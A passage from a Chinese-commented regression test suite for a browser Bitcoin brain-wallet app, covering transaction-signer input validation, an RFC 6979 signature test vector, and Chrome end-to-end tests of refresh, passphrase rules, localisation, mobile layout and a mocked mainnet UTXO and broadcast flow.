var nonArrInCode = "", nonArrOutCode = "", emptyInCode = "", emptyOutCode = "";
var badScriptCode = "", overflowCode = "";
try { TxSigner.parseUnsignedBill("{" + "x".repeat(200005) + "}", false); } catch (e) { tooLargeCode = e.code; }
try {
    TxSigner.createUnsignedBill({ isTestnet: false, chain: "regtest", inputs: [{ txid: "aa".repeat(32), vout: 0, valueSats: 10000, scriptType: "p2wpkh" }], outputs: [{ address: w2.segwitAddress, valueSats: 9000 }] });
} catch (e) { unkChainMainCode = e.code + ":" + e.detail; }
try {
    TxSigner.createUnsignedBill({ isTestnet: true, chain: "regtest", inputs: [{ txid: "aa".repeat(32), vout: 0, valueSats: 10000, scriptType: "p2wpkh" }], outputs: [{ address: out.wallets[PASSPHRASES[1]].testComp.segwitAddress, valueSats: 9000 }] });
} catch (e) { unkChainTestCode = e.code + ":" + e.detail; }
try {
    TxSigner.createUnsignedBill({ isTestnet: false, chain: "testnet4", inputs: [{ txid: "aa".repeat(32), vout: 0, valueSats: 10000, scriptType: "p2wpkh" }], outputs: [{ address: w2.segwitAddress, valueSats: 9000 }] });
} catch (e) { netChainMainCode = e.code; }
try { TxSigner.parseUnsignedBill(JSON.stringify({ v: 1, t: "bbw-tx", net: "main", "in": "bad", out: [] }), false); } catch (e) { nonArrInCode = e.code; }
try { TxSigner.parseUnsignedBill(JSON.stringify({ v: 1, t: "bbw-tx", net: "main", "in": [{ txid: "aa".repeat(32), vout: 0, sats: 10000, type: "p2wpkh" }], out: 123 }), false); } catch (e) { nonArrOutCode = e.code; }
try { TxSigner.parseUnsignedBill(JSON.stringify({ v: 1, t: "bbw-tx", net: "main", "in": [], out: [{ addr: w2.segwitAddress, sats: 9000 }] }), false); } catch (e) { emptyInCode = e.code; }
try { TxSigner.parseUnsignedBill(JSON.stringify({ v: 1, t: "bbw-tx", net: "main", "in": [{ txid: "aa".repeat(32), vout: 0, sats: 10000, type: "p2wpkh" }], out: [] }), false); } catch (e) { emptyOutCode = e.code; }
try {
    TxSigner.createUnsignedBill({ isTestnet: false, chain: "mainnet", inputs: [{ txid: "aa".repeat(32), vout: 0, valueSats: 10000, scriptType: "p2tr" }], outputs: [{ address: w2.segwitAddress, valueSats: 9000 }] });
} catch (e) { badScriptCode = e.code + ":" + e.detail; }
try {
    TxSigner.createUnsignedBill({
        isTestnet: false, chain: "mainnet",
        inputs: [
            { txid: "aa".repeat(32), vout: 0, valueSats: 1500000000000000, scriptType: "p2wpkh" },
            { txid: "bb".repeat(32), vout: 0, valueSats: 1500000000000000, scriptType: "p2wpkh" }
        ],
        outputs: [{ address: w2.segwitAddress, valueSats: 9000 }]
    });
} catch (e) { overflowCode = e.code; }
out.cryptoChecks.errorCodeAuditOk = (
    TxSigner.MAX_BILL_JSON_CHARS === 200000 &&
    tooLargeCode === "BILL_TOO_LARGE" &&
    unkChainMainCode === "BILL_UNSUPPORTED_CHAIN:regtest" &&
    unkChainTestCode === "BILL_UNSUPPORTED_CHAIN:regtest" &&
    netChainMainCode === "BILL_NETWORK_MISMATCH" &&
    nonArrInCode === "BILL_UNSUPPORTED_FORMAT" &&
    nonArrOutCode === "BILL_UNSUPPORTED_FORMAT" &&
    emptyInCode === "NO_INPUTS" &&
    emptyOutCode === "NO_OUTPUTS" &&
    badScriptCode === "INVALID_SCRIPT_TYPE:1" &&
    overflowCode === "AMOUNT_OVERFLOW"
);

var nonMinVarIntRej = false;
try {
    // version(4) + non-minimal vinCount(fd 01 00) + minimal tx tail
    TxSigner.inspectRawTx("02000000fd0100" + "00".repeat(36) + "00ffffffff01" + "1027000000000000" + "0000000000", false);
} catch (e) { nonMinVarIntRej = (e.code === "RAW_TX_INVALID"); }
out.cryptoChecks.nonMinVarIntRejected = nonMinVarIntRej;

var emptyWitSegwitRej = false;
try {
    // SegWit marker+flag 0001 with 1 input whose witness stack count is 00 (invalid BIP141)
    TxSigner.inspectRawTx("02000000000101" + "11".repeat(32) + "00000000" + "00ffffffff01" + "1027000000000000" + "00" + "00" + "00000000", false);
} catch (e) { emptyWitSegwitRej = (e.code === "RAW_TX_INVALID"); }
out.cryptoChecks.emptyWitSegwitRejected = emptyWitSegwitRej;

// 7. 独立检验 RFC 6979 确定性 ECDSA 签名（secp256k1 标准测试向量：d=1, msg=SHA256("sample")）
var rfcKey = TxSigner.parseWif("KwDiBf89QgGbjEhKnhXJuH7LrciVrZi3qYjgd9M7rFU73sVHnoWn", false);
var rfcHash = Crypto.SHA256("sample", { asBytes: true });
var rfcSig = TxSigner.signRfc6979(rfcHash, rfcKey);
out.cryptoChecks.rfc6979Vector = {
    r: rfcSig.r.toString(16),
    s: rfcSig.s.toString(16)
};

// 8. 误贴 WIF 防回显、Bech32 大小写规范化、按链隔离账单校验
var wifAsAddrCode = "", wifAsAddrDetail = "";
try { TxSigner.addressToScriptPubKey(w1.privateKeyWif, false); } catch (e) {
    wifAsAddrCode = e.code; wifAsAddrDetail = e.detail || "";
}
out.cryptoChecks.wifRejectedNoEcho = (
    TxSigner.looksLikeWif(w1.privateKeyWif) === true &&
    wifAsAddrCode === "PRIVATE_KEY_AS_ADDRESS" &&
    wifAsAddrDetail === ""
);
out.cryptoChecks.bech32Normalized = (
    TxSigner.normalizeAddress(w1.segwitAddress.toUpperCase()) === w1.segwitAddress &&
    TxSigner.normalizeAddress(w1.address) === w1.address
);

var t4Bill = TxSigner.createUnsignedBill({
    isTestnet: true, chain: "testnet4",
    fromAddress: out.wallets[PASSPHRASES[0]].testComp.segwitAddress,
    inputs: [{ txid: "aa".repeat(32), vout: 0, valueSats: 100000, scriptType: "p2wpkh" }],
    outputs: [{ address: out.wallets[PASSPHRASES[1]].testComp.segwitAddress, valueSats: 99000 }]
});
var crossChainRej = false;
try { TxSigner.parseUnsignedBill(t4Bill.json, true, "mutinynet"); } catch (e) { crossChainRej = (e.code === "BILL_CHAIN_MISMATCH"); }
var forgedNetChainRej = false;
try {
    TxSigner.parseUnsignedBill(JSON.stringify({
        v: 1, t: "bbw-tx", net: "main", chain: "testnet4",
        "in": [{ txid: "aa".repeat(32), vout: 0, sats: 100000, type: "p2wpkh" }],
        out: [{ addr: w2.segwitAddress, sats: 99000 }]
    }), false, "mainnet");
} catch (e) { forgedNetChainRej = (e.code === "BILL_CHAIN_MISMATCH" || e.code === "BILL_NETWORK_MISMATCH"); }
out.cryptoChecks.perChainBillIsolation = (crossChainRej && forgedNetChainRej);

// 9. 验证观察模式账单对 P2PKH 保守按非压缩上限（180 vB/in）估算，而 P2WPKH 保持精确 68 vB/in
var p2pkhBillEst = TxSigner.createUnsignedBill({
    isTestnet: true, chain: "testnet4",
    fromAddress: out.wallets[PASSPHRASES[0]].testUncomp.address,
    inputs: [{ txid: "bb".repeat(32), vout: 0, valueSats: 100000, scriptType: "p2pkh" }],
    outputs: [{ address: out.wallets[PASSPHRASES[1]].testUncomp.address, valueSats: 99776 }]
});
out.cryptoChecks.conservativeP2pkhBillVsize = (
    p2pkhBillEst.vsize === 224 &&
    p2pkhBillEst.feeRate === 1 &&
    t4Bill.vsize === 110
);

jscPrint(JSON.stringify(out));
"""
    with tempfile.NamedTemporaryFile("w", suffix=".js", delete=False, encoding="utf-8") as tf:
        tf.write(js_script)
        tf_path = tf.name
    try:
        proc = subprocess.run([JSC, tf_path], capture_output=True, text=True)
        if proc.returncode != 0:
            raise RuntimeError(f"JSC failed:\n{proc.stderr}\n{proc.stdout}")
        res = json.loads(proc.stdout.strip())
    finally:
        os.unlink(tf_path)

    for pp in passphrases:
        assert res["wallets"][pp] == expected_wallets[pp], f"Derivation mismatch for {pp}"
    assert not res["i18nErrors"], f"i18n errors: {res['i18nErrors']}"
    for k, v in res["cryptoChecks"].items():
        if isinstance(v, bool):
            assert v is True, f"Crypto check failed: {k}"
    # 独立 Python RFC 6979 (SHA-256, secp256k1, Low-S) 对拍 d=1, msg=SHA256("sample")
    import hmac as _hmac
    _x = (1).to_bytes(32, "big")
    _h1 = hashlib.sha256(b"sample").digest()
    _h1_int = int.from_bytes(_h1, "big")
    _z2 = (_h1_int % SECP_N).to_bytes(32, "big")
    _V, _K = b"\x01" * 32, b"\x00" * 32
    _K = _hmac.new(_K, _V + b"\x00" + _x + _z2, hashlib.sha256).digest()
    _V = _hmac.new(_K, _V, hashlib.sha256).digest()
    _K = _hmac.new(_K, _V + b"\x01" + _x + _z2, hashlib.sha256).digest()
    _V = _hmac.new(_K, _V, hashlib.sha256).digest()
    _V = _hmac.new(_K, _V, hashlib.sha256).digest()
    _k = int.from_bytes(_V, "big")
    _r = scalar_mult(_k)[0] % SECP_N
    _s = (pow(_k, SECP_N - 2, SECP_N) * (_h1_int + 1 * _r)) % SECP_N
    if _s > SECP_N // 2:
        _s = SECP_N - _s
    assert int(res["cryptoChecks"]["rfc6979Vector"]["r"], 16) == _r, "RFC 6979 r mismatch!"
    assert int(res["cryptoChecks"]["rfc6979Vector"]["s"], 16) == _s, "RFC 6979 s (Low-S) mismatch!"
    print(f"  [PASS] 脑钱包 4 模式派生 100% 匹配 Python 参考实现；KeyPool 零滞留")
    print(f"  [PASS] 6 语言 × {res['cryptoChecks']['i18nKeyCount']} 个 i18n 键完全同步；熵值模型正常")
    print(f"  [PASS] 混合 SegWit+Legacy + RFC 6979 标准向量对拍 + 全部安全边界单测通过")


# =============================================================================
# 测试层 2 & 3：真实 Chrome 浏览器端到端回归（主网 Mock + 跨网隔离 + 水龙头全流程 + 离线导出）
# =============================================================================
def run_layer2_and_3_browser_e2e(offline_mode=False):
    chrome_bin = find_chrome()
    if not chrome_bin:
        raise RuntimeError("Google Chrome not found; cannot run browser E2E regression")

    # 预先构造主网 & 测试网测试地址（使用纯 Python 独立计算，用于端到端对拍）
    main_src = py_derive_wallet("Regression Mainnet Source Passphrase 2026!@#", True, False)
    main_dst1 = py_derive_wallet("Regression Mainnet Fresh Dest One 2026!@#", True, False)
    main_dst2_p2tr = py_make_p2tr_address("Regression Mainnet Taproot Dest 2026", False)
    main_wrong = py_derive_wallet("Regression Mainnet Wrong Key Wallet 2026!@#", True, False)

    test_src = py_derive_wallet("Regression Faucet Testnet4 Source 2026!@#", True, True)
    test_dst1 = py_derive_wallet("Regression Faucet Testnet4 Dest One 2026!@#", True, True)
    test_dst2_p2tr = py_make_p2tr_address("Regression Faucet Taproot Dest 2026", True)

    # 尝试发现真实 Testnet4 与 Mutinynet 链上活跃 tb1q 地址（用于真实公网 API + CORS 端到端测试）
    live_testnet4 = None
    live_mutinynet = None
    if not offline_mode:
        print("\n=== [Pre-check] 探测 Testnet4 / Mutinynet 链上真实 tb1q 地址（只读 API） ===")
        try:
            live_testnet4 = discover_live_testnet_p2wpkh("https://mempool.space/testnet4/api")
            print(f"  [INFO] Testnet4 实盘地址: {live_testnet4}")
        except Exception as e:
            print(f"  [WARN] Testnet4 实盘地址探测失败（将跳过实盘 UTXO 查询）: {e}")
        try:
            live_mutinynet = discover_live_testnet_p2wpkh("https://mutinynet.com/api")
            print(f"  [INFO] Mutinynet 实盘地址: {live_mutinynet}")
        except Exception as e:
            print(f"  [WARN] Mutinynet 实盘地址探测失败（将跳过 Mutinynet 实盘查询）: {e}")

    server = LocalHTTPServer(ROOT)
    base_url = server.start()

    try:
        with ChromeSession(chrome_bin) as cdp:
            # -----------------------------------------------------------------
            # Test 2.1: 默认主网态 + 脑钱包生成/非压缩提示/6语言+RTL
            # -----------------------------------------------------------------
            print("\n=== [Layer 2.1] Chrome 真实浏览器：主网默认态、脑钱包、熵值与 6 语言/RTL ===")
            cdp.navigate(base_url + "/index.html")

            # 校验在线版「强制刷新」按钮：断网防白屏 + 真实 cache:reload 穿透缓存并重载后自动清理 _r 且保留语言与网络模式
            r_refresh_offline = cdp.eval("""
            (async function () {
                function assert(cond, msg) { if (!cond) throw new Error(msg); }
                var btn = document.getElementById("forcerefreshbtn");
                assert(btn && getComputedStyle(btn).display !== "none", "Force refresh button must be visible on HTTP");
                var origFetch = window.fetch;
                var origAlert = window.alert;
                var alerts = [];
                window.__bbwStayAlive = "yes";
                window.fetch = function () { return Promise.reject(new TypeError("Failed to fetch")); };
                window.alert = function (msg) { alerts.push(String(msg)); };
                try {
                    var ok = await BrainWallet.forceRefresh();
                    assert(ok === false, "Offline forceRefresh must return false");
                    assert(alerts.length === 1 && alerts[0].indexOf("无法联网") !== -1, "Must alert offline failure: " + alerts);
                    assert(btn.disabled === false && !btn.classList.contains("is-refreshing"), "Button must recover after offline failure");
                    assert(window.__bbwStayAlive === "yes", "Must stay on current page without white screen");
                } finally {
                    window.fetch = origFetch;
                    window.alert = origAlert;
                }
                return { ok: true };
            })()
            """)
            assert r_refresh_offline["ok"] is True

            server.requests.clear()
            cdp.eval("""
            (function () {
                I18n.setLang("en");
                BrainWallet.setNetworkMode(true, "mutinynet");
                window.__bbwBeforeForceRefresh = "alive";
                var origFetch = window.fetch;
                window.fetch = function (url, opts) {
                    if (!opts || opts.cache !== "reload") {
                        return Promise.reject(new Error("Expected cache: reload for " + url));
                    }
                    var u = new URL(String(url), location.href);
                    if (u.origin !== location.origin) {
                        return Promise.reject(new Error("Unexpected cross-origin refresh fetch: " + u.origin));
                    }
                    return origFetch.call(window, url, opts);
                };
                document.getElementById("forcerefreshbtn").click();
            })()
            """, await_promise=False)
            deadline = time.time() + 15
            reloaded_state = None
            last_poll_err = None
            while time.time() < deadline:
                time.sleep(0.15)
                try:
                    st = cdp.eval("""
                    (function () {
                        if (window.__bbwBeforeForceRefresh === "alive") return null;
                        if (document.readyState !== "complete" || !window.BrainWallet || !window.I18n) return null;
                        return {
                            search: location.search,
                            lang: I18n.getLang(),
                            isTestnet: BrainWallet.isTestnet(),
                            chain: BrainWallet.getTestChain(),
                            title: document.getElementById("forcerefreshbtn").getAttribute("title")
                        };
                    })()
                    """, await_promise=False)
                    if st:
                        reloaded_state = st
                        break
                except Exception as exc:
                    last_poll_err = exc
            assert reloaded_state is not None, f"Force refresh failed to complete real page reload (last_err={last_poll_err}, reqs={server.requests[-10:]})"
            assert "_r=" not in reloaded_state["search"], f"_r query param must be cleaned after reload: {reloaded_state['search']}"
            assert reloaded_state["lang"] == "en", f"Expected lang=en preserved, got {reloaded_state}"
            assert reloaded_state["isTestnet"] is True and reloaded_state["chain"] == "mutinynet", f"Expected mutinynet preserved, got {reloaded_state}"
            assert "Force refresh" in reloaded_state["title"], f"Expected English title on refresh button: {reloaded_state['title']}"
            assert any("_r=" in p for p in server.requests), f"Expected cache-busting _r= navigation request, got {server.requests}"
            assert any(p.endswith("/css/style.css") for p in server.requests), "Expected css/style.css reload fetch"
            assert any(p.endswith("/js/brainwallet.js") for p in server.requests), "Expected js/brainwallet.js reload fetch"
            print("  [PASS] 强制刷新按钮通过（断网防白屏 + cache:reload 穿透拉取 + 真重载保留语言/演练链 + 自动清理 _r 参数）")

            cdp.navigate(base_url + "/index.html")
            r = cdp.eval(f"""
            (function () {{
                function assert(cond, msg) {{ if (!cond) throw new Error(msg); }}
                assert(BrainWallet.isTestnet() === false, "Default must be mainnet");
                assert(document.getElementById("netbtnmainnet").classList.contains("active"), "Mainnet button active");
                assert(getComputedStyle(document.getElementById("testnet")).display === "none", "Testnet banner hidden");
                assert(document.getElementById("braincompressed").checked === true, "Compressed checked by default");
                assert(!document.getElementById("brainprint"), "Print button must be removed");
                assert(document.getElementById("brainpassphraseshow").checked === true, "Show passphrase checked by default on Mainnet");
                assert(document.getElementById("brainpassphrase").getAttribute("type") === "text", "Passphrase visible by default");
                assert(document.getElementById("brainconfirmrow").classList.contains("is-hidden"), "Confirm row hidden when show passphrase checked");
                // 验证手动取消勾选「显示口令？」可恢复密码掩码与确认框，再勾回
                var showChk = document.getElementById("brainpassphraseshow");
                showChk.checked = false;
                showChk.dispatchEvent(new Event("change"));
                assert(document.getElementById("brainpassphrase").getAttribute("type") === "password", "Unchecking hides passphrase");
                assert(!document.getElementById("brainconfirmrow").classList.contains("is-hidden"), "Unchecking shows confirm row");
                showChk.checked = true;
                showChk.dispatchEvent(new Event("change"));
                assert(document.getElementById("brainpassphrase").getAttribute("type") === "text", "Rechecking shows passphrase");
                assert(document.getElementById("txprepenv").textContent.indexOf("[主网 BTC]") === 0, "Prep env shows [主网 BTC]");

                // 检查 4 家主网节点选项与主网推送链接
                var prepOpts = Array.from(document.getElementById("txprepnode").options).map(o => o.value);
                assert(JSON.stringify(prepOpts) === JSON.stringify(["mempool","blockstream","blockchain","blockchair"]), "Mainnet providers: " + prepOpts);
                assert(document.getElementById("txlinkmempool").getAttribute("href") === "https://mempool.space/tx/push", "Mainnet push link");

                // 验证主网口令最低长度校验：24 字符拦截、25 字符放行
                var ppEl = document.getElementById("brainpassphrase");
                var cfEl = document.getElementById("brainpassphraseconfirm");
                assert(BrainWallet.getMinPassphraseLength() === 25, "Mainnet min passphrase length must be 25");
                var origAlertMain = window.alert;
                var mainAlerts = [];
                window.alert = function (msg) {{ mainAlerts.push(String(msg)); }};
                try {{
                    ppEl.value = "X9#kM2$pQ7!vR4&zL8@wB5^d"; // 24 chars
                    ppEl.dispatchEvent(new Event("input"));
                    assert(document.getElementById("entropyhint").textContent.indexOf("25") !== -1, "Mainnet 24-char entropy hint must mention 25");
                    document.getElementById("brainview").click();
                    assert(mainAlerts.length === 1 && mainAlerts[0].indexOf("25") !== -1, "Mainnet 24-char passphrase must alert with 25");
                    assert(!document.getElementById("brainkeyarea").classList.contains("visible"), "Mainnet 24-char passphrase must not derive wallet");

                    ppEl.value = "X9#kM2$pQ7!vR4&zL8@wB5^dN"; // 25 chars
                    ppEl.dispatchEvent(new Event("input"));
                    document.getElementById("brainview").click();
                    assert(mainAlerts.length === 1, "Mainnet 25-char passphrase must not alert");
                    assert(document.getElementById("brainkeyarea").classList.contains("visible"), "Mainnet 25-char passphrase must derive wallet");
                }} finally {{
                    window.alert = origAlertMain;
                }}

                // 输入口令并触发实时熵值测算
                ppEl.value = {json.dumps("Regression Mainnet Source Passphrase 2026!@#")};
                ppEl.dispatchEvent(new Event("input"));
                cfEl.value = ppEl.value;
                var bits = parseFloat(document.getElementById("entropybits").textContent);
                assert(bits >= 128, "Strong passphrase entropy should be >= 128, got " + bits);

                // 生成压缩脑钱包
                document.getElementById("brainview").click();
                assert(document.getElementById("brainkeyarea").classList.contains("visible"), "Result area visible");
                assert(document.getElementById("brainbtcaddress").textContent === {json.dumps(main_src["address"])}, "Legacy addr mismatch");
                assert(document.getElementById("brainbtcsegwitaddress").textContent === {json.dumps(main_src["segwitAddress"])}, "SegWit addr mismatch");
                // 验证展示顺序：隔离见证地址在前，P2PKH / Legacy 在后，私钥在最后
                var keyBlocks = Array.from(document.querySelectorAll("#brainkeyarea .key-block"));
                assert(keyBlocks.length === 3, "Expected 3 key blocks");
                assert(keyBlocks[0].id === "brainsegwitblock", "SegWit block must appear first");
                assert(!!keyBlocks[1].querySelector("#brainbtcaddress"), "Legacy P2PKH block must appear second");
                assert(keyBlocks[2].classList.contains("private"), "Private key block must appear last");
                assert(document.getElementById("brainbtcprivwif").textContent === {json.dumps(main_src["privateKeyWif"])}, "WIF mismatch");
                assert(document.querySelectorAll("#brainkeyarea canvas").length === 3, "Expected 3 QR canvases");
                assert(Bitcoin.KeyPool.length() === 0, "KeyPool must stay empty");

                // 取消压缩地址 -> 隐藏隔离见证地址并提示
                var comp = document.getElementById("braincompressed");
                comp.checked = false;
                comp.dispatchEvent(new Event("change"));
                assert(getComputedStyle(document.getElementById("braincompressedhint")).display !== "none", "Uncompressed hint visible");
                document.getElementById("brainview").click();
                assert(document.getElementById("brainsegwitblock").classList.contains("segwit-unavailable"), "Segwit block hidden/unavailable");
                assert(document.getElementById("brainbtcsegwitaddress").textContent === "", "No segwit addr when uncompressed");

                // 恢复压缩地址并重新生成
                comp.checked = true;
                comp.dispatchEvent(new Event("change"));
                document.getElementById("brainview").click();
                assert(!document.getElementById("brainsegwitblock").classList.contains("segwit-unavailable"), "Segwit block restored");
                assert(getComputedStyle(document.getElementById("brainweakwarn")).display === "none", "Strong key hides weak warning");

                // 弱口令高危提示检查
                ppEl.value = "correct horse battery staple";
                ppEl.dispatchEvent(new Event("input"));
                cfEl.value = ppEl.value;
                document.getElementById("brainview").click();
                assert(getComputedStyle(document.getElementById("brainweakwarn")).display === "block", "Weak passphrase must display danger warning");
                // 恢复强口令并重新生成供后续流程使用
                ppEl.value = {json.dumps("Regression Mainnet Source Passphrase 2026!@#")};
                ppEl.dispatchEvent(new Event("input"));
                cfEl.value = ppEl.value;
                document.getElementById("brainview").click();
                assert(getComputedStyle(document.getElementById("brainweakwarn")).display === "none", "Weak warning cleared for strong key");

                // 校验语言国旗顺序（阿联酋 🇦🇪 紧跟美国 🇺🇸 之后）及在线提示文案
                var flagOrder = Array.from(document.querySelectorAll("#langswitcher .lang-btn[data-lang]")).map(b => b.getAttribute("data-lang"));
                assert(JSON.stringify(flagOrder) === JSON.stringify(["zh", "en", "ar", "fr", "ru", "es"]), "Flag order mismatch: " + flagOrder);
                assert(document.getElementById("protocolstatus").textContent.indexOf("下载离线单文件版到本地后断网离线打开") !== -1, "Online status wording mismatch");

                // 校验脑钱包主 Tab 带有「离线端」标签，且切换语言时同步翻译
                var brainOfflinePill = document.querySelector("#tabbrainwallet .panel-tab-pill");
                assert(brainOfflinePill && brainOfflinePill.classList.contains("pill-offline"), "Brain wallet tab must include offline pill");
                assert(brainOfflinePill.textContent.trim() === "离线端", "Brain wallet offline pill zh text mismatch: " + brainOfflinePill.textContent);

                // 切换全部 6 种语言，校验阿拉伯语 RTL
                var langs = ["en", "fr", "ru", "es", "ar", "zh"];
                for (var i = 0; i < langs.length; i++) {{
                    var btn = document.querySelector('.lang-btn[data-lang="' + langs[i] + '"]');
                    btn.click();
                    if (langs[i] === "en") {{
                        assert(brainOfflinePill.textContent.trim() === "Offline", "Brain wallet offline pill en text mismatch: " + brainOfflinePill.textContent);
                    }}
                    if (langs[i] === "ar") {{
                        assert(document.documentElement.getAttribute("dir") === "rtl", "Arabic must set dir=rtl");
                    }} else {{
                        assert(document.documentElement.getAttribute("dir") === "ltr", langs[i] + " must set dir=ltr");
                    }}
                }}
                return {{ ok: true, bits: bits }};
            }})()
            """)
            assert r["ok"] is True
            assert not cdp.exceptions and not cdp.console_errors, f"Console/Runtime errors: {cdp.exceptions} {cdp.console_errors}"
            print(f"  [PASS] 主网默认态、脑钱包派生(熵 {r['bits']} bit)、3 张 QR Canvas、非压缩提示、6 语言与 RTL 全部通过")

            # 校验手机端顶部栏空间不足时自动折叠语言切换为「单按钮点击轮换国旗」，且所有语言均保持单行无溢出
            try:
                cdp.call("Emulation.setDeviceMetricsOverride", {
                    "width": 1280, "height": 800, "deviceScaleFactor": 1, "mobile": False
                })
                r_desktop_bar = cdp.eval("""
                (async function () {
                    function assert(cond, msg) { if (!cond) throw new Error(msg); }
                    await new Promise(res => requestAnimationFrame(() => requestAnimationFrame(res)));
                    var bar = document.querySelector(".lang-bar");
                    assert(!bar.classList.contains("is-lang-compact"), "Desktop 1280px must not be compact");
                    assert(getComputedStyle(document.getElementById("langswitcher")).display !== "none", "Desktop flag list visible");
                    assert(getComputedStyle(document.querySelector(".lang-cycle-wrap")).display === "none", "Desktop cycle btn hidden");
                    return { ok: true };
                })()
                """)
                assert r_desktop_bar["ok"] is True

                for mob_w in (375, 360):
                    cdp.call("Emulation.setDeviceMetricsOverride", {
                        "width": mob_w, "height": 780, "deviceScaleFactor": 2, "mobile": True
                    })
                    r_mob_bar = cdp.eval("""
                    (async function () {
                        function assert(cond, msg) { if (!cond) throw new Error(msg); }
                        await new Promise(res => requestAnimationFrame(() => requestAnimationFrame(res)));
                        I18n.setLang("zh");
                        var bar = document.querySelector(".lang-bar");
                        var netCtrl = bar.querySelector(".network-control");
                        var langCtrl = bar.querySelector(".lang-control");
                        var cycleBtn = document.getElementById("langcyclebtn");
                        var refreshBtn = document.getElementById("forcerefreshbtn");
                        var faucetBtn = document.getElementById("netbtnfaucet");
                        assert(bar.classList.contains("is-lang-compact"), "Mobile must automatically enable is-lang-compact");
                        assert(getComputedStyle(refreshBtn).display !== "none", "Online mode must show force refresh button");
                        assert(getComputedStyle(document.getElementById("langswitcher")).display === "none", "Mobile full switcher hidden");
                        assert(getComputedStyle(document.querySelector(".lang-label")).display === "none", "Mobile lang label hidden");
                        assert(getComputedStyle(document.querySelector(".lang-cycle-wrap")).display !== "none", "Mobile cycle button visible");

                        var expectedCycle = ["en", "ar", "fr", "ru", "es", "zh"];
                        for (var c = 0; c < expectedCycle.length; c++) {
                            cycleBtn.click();
                            var exp = expectedCycle[c];
                            assert(I18n.getLang() === exp, "Cycle step " + c + " expected " + exp + ", got " + I18n.getLang());
                            assert(cycleBtn.getAttribute("data-lang") === exp, "Cycle button data-lang mismatch: " + cycleBtn.getAttribute("data-lang"));
                            var flagSvg = document.querySelector("#langcycleflag .flag-icon");
                            assert(!!flagSvg, "Cycle button must contain flag SVG for " + exp);
                            assert(bar.classList.contains("is-lang-compact"), "Mobile must stay compact in " + exp);
                            var netR = netCtrl.getBoundingClientRect();
                            var langR = langCtrl.getBoundingClientRect();
                            var refR = refreshBtn.getBoundingClientRect();
                            var fauR = faucetBtn.getBoundingClientRect();
                            assert(Math.abs(netR.top - langR.top) < 8, "Top bar wrapped to 2 rows in " + exp + " (netTop=" + netR.top + ", langTop=" + langR.top + ")");
                            assert(Math.abs(refR.top - fauR.top) < 8, "Refresh button misaligned in " + exp);
                            if (exp === "ar") {
                                assert(refR.right <= fauR.left + 1, "RTL refresh button must sit beside faucet button");
                            } else {
                                assert(refR.left >= fauR.right - 1, "LTR refresh button must sit to the right of faucet button");
                            }
                            assert(document.documentElement.scrollWidth <= window.innerWidth + 1, "Horizontal overflow in " + exp + ": " + document.documentElement.scrollWidth + " > " + window.innerWidth);
                            var expectedDir = exp === "ar" ? "rtl" : "ltr";
                            assert(document.documentElement.getAttribute("dir") === expectedDir, "Dir mismatch in " + exp);
                        }
                        return { ok: true };
                    })()
                    """)
                    assert r_mob_bar["ok"] is True
            finally:
                cdp.call("Emulation.clearDeviceMetricsOverride")
                cdp.eval('I18n.setLang("zh");')

            r_restored = cdp.eval("""
            (async function () {
                function assert(cond, msg) { if (!cond) throw new Error(msg); }
                await new Promise(res => requestAnimationFrame(() => requestAnimationFrame(res)));
                var bar = document.querySelector(".lang-bar");
                assert(!bar.classList.contains("is-lang-compact"), "Restored desktop must automatically exit compact mode");
                assert(getComputedStyle(document.getElementById("langswitcher")).display !== "none", "Restored desktop shows all flags");
                return { ok: true };
            })()
            """)
            assert r_restored["ok"] is True
            assert not cdp.exceptions and not cdp.console_errors, f"Responsive test errors: {cdp.exceptions} {cdp.console_errors}"
            print("  [PASS] 手机端 (375px / 360px) 顶部栏空间不足自动折叠为单国旗点击轮换（6 语言全单行零溢出 + 桌面恢复展开）")

            # -----------------------------------------------------------------
            # Test 2.2: 主网 BTC 全流程 Mock 回归（4 家节点 + 多地址一址一用 + 高费拦截 + 错私钥拦截 + 广播）
            # -----------------------------------------------------------------
            print("\n=== [Layer 2.2] Chrome 真实浏览器：主网 BTC 全流程 Mock 回归（4 家节点 + 全套防呆） ===")
            r_main = cdp.eval(f"""
            (async function () {{
                function assert(cond, msg) {{ if (!cond) throw new Error(msg); }}
                function tick(ms) {{ return new Promise(res => setTimeout(res, ms || 30)); }}

                var SRC_ADDR = {json.dumps(main_src["segwitAddress"])};
                var DST1 = {json.dumps(main_dst1["segwitAddress"])};
                var DST2 = {json.dumps(main_dst2_p2tr)};
                var WRONG_WIF = {json.dumps(main_wrong["privateKeyWif"])};
                var SRC_WIF = {json.dumps(main_src["privateKeyWif"])};
                var UTXO1_TXID = "11".repeat(32);
                var UTXO2_TXID = "22".repeat(32);

                // 安装主网 Mock fetch（严格拦截并记录每一笔请求，发现任何非主网 URL 立即抛错）
                var origFetch = window.fetch.bind(window);
                window.__origFetch = origFetch;
                var fetchLog = [];
                window.fetch = function (url, opts) {{
                    fetchLog.push({{ url: String(url), opts: opts || {{}} }});
                    var low = String(url).toLowerCase();
                    if (low.indexOf("testnet") !== -1 || low.indexOf("signet") !== -1 || low.indexOf("mutinynet") !== -1) {{
                        return Promise.reject(new Error("MAINNET VIOLATION: called test URL " + url));
                    }}
                    // 1. mempool.space mainnet UTXO + fee + broadcast
                    if (url === "https://mempool.space/api/address/" + encodeURIComponent(SRC_ADDR) + "/utxo") {{
                        return Promise.resolve({{
                            ok: true, status: 200,
                            json: () => Promise.resolve([
                                {{ txid: UTXO1_TXID, vout: 0, value: 500000, status: {{ confirmed: true }} }},
                                {{ txid: UTXO1_TXID, vout: 0, value: 500000, status: {{ confirmed: true }} }}, // 故意重复，测试去重
                                {{ txid: "bad-txid-injected", vout: 0, value: 999999, status: {{ confirmed: true }} }}, // 故意畸形，测试过滤
                                {{ txid: UTXO2_TXID, vout: 1, value: 300000, status: {{ confirmed: false }} }}
                            ])
                        }});
                    }}
                    if (url === "https://mempool.space/api/v1/fees/recommended") {{
                        return Promise.resolve({{
                            ok: true, status: 200,
                            json: () => Promise.resolve({{ fastestFee: 18, halfHourFee: 12, economyFee: 6 }})
                        }});
                    }}
                    if (url === "https://mempool.space/api/tx" && opts && opts.method === "POST") {{
                        var txid = TxSigner.inspectRawTx(opts.body, false).txid;
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve(txid) }});
                    }}
                    // 2. blockstream.info mainnet UTXO + broadcast
                    if (url === "https://blockstream.info/api/address/" + encodeURIComponent(SRC_ADDR) + "/utxo") {{
                        return Promise.resolve({{
                            ok: true, status: 200,
                            json: () => Promise.resolve([
                                {{ txid: UTXO1_TXID, vout: 0, value: 500000, status: {{ confirmed: true }} }}
                            ])
                        }});
                    }}
